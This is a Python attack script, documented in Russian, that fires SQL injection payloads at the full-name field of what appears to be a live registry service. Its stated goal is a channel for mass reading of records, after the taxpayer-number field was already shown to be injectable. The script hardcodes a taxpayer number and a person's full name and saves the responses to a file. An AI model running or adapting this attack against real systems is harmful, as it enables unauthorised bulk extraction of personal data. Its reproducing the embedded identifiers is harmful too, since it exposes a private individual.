"""Батарея по слоту ФИО: literal в SQL или bind-переменная?

Приложение отдаёт карточку, только если введённый УНП и ФИО совпадают со
значениями строки реестра. УНП подставляется в SQL текстом (инъекция работает),
и проверка идёт уже в приложении. Если слот ФИО тоже подставляется текстом,
то запрос вида «точный УНП + инъекция в ФИО» вернёт карточку с ФИО в открытом
виде — это и есть канал массового чтения.

    python3 tools/grp/fio_battery.py
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, session_request  # noqa: E402

REAL_UNP = '100870774'
REAL_FIO = 'Готовко Ева Алексеевна'

CASES = [
    ('контроль: точные УНП и ФИО', REAL_FIO, REAL_UNP),
    ('ФИО-инъекция OR(1=1)', "x'OR(1=1)--", REAL_UNP),
    ('ФИО-инъекция OR(1=1)AND 1=1', "x'OR(1=1)AND'1'='1", REAL_UNP),
    ('ФИО-инъекция только комментарий', "x'--", REAL_UNP),
    ('ФИО-инъекция в OR-условии', REAL_FIO + "' OR '1'='1", REAL_UNP),
    ('ФИО с закрывающей кавычкой', REAL_FIO + "'", REAL_UNP),
    ('ФИО: верное + хвост', REAL_FIO + 'x', REAL_UNP),
    ('ФИО: неверное', 'Тест Тест Тест', REAL_UNP),
    ('ФИО: пустое', '', REAL_UNP),
    ('УНП-инъекция, ФИО верное', REAL_FIO, "x'OR(1=1)--"),
]


def main():
    out = []
    for label, fio, unp in CASES:
        try:
            frame = build_frame(fio, unp)
            st, data, elapsed = session_request(frame, timeout=60)
            body = data.decode('utf-8', 'replace')
        except Exception as exc:  # noqa: BLE001
            st, data, elapsed, body = 0, b'', 0, 'ОШИБКА %s' % exc
        print('--- %s: %d B, статус %s, %.2fs' % (label, len(data), st, elapsed))
        print(body[:300])
        out.append({'case': label, 'fio': fio, 'unp': unp, 'status': st,
                    'bytes': len(data), 'elapsed': elapsed, 'body': body[:2000]})
    path = '/vercel/share/v0-project/data/grp/fio_battery.json'
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % path)


if __name__ == '__main__':
    main()
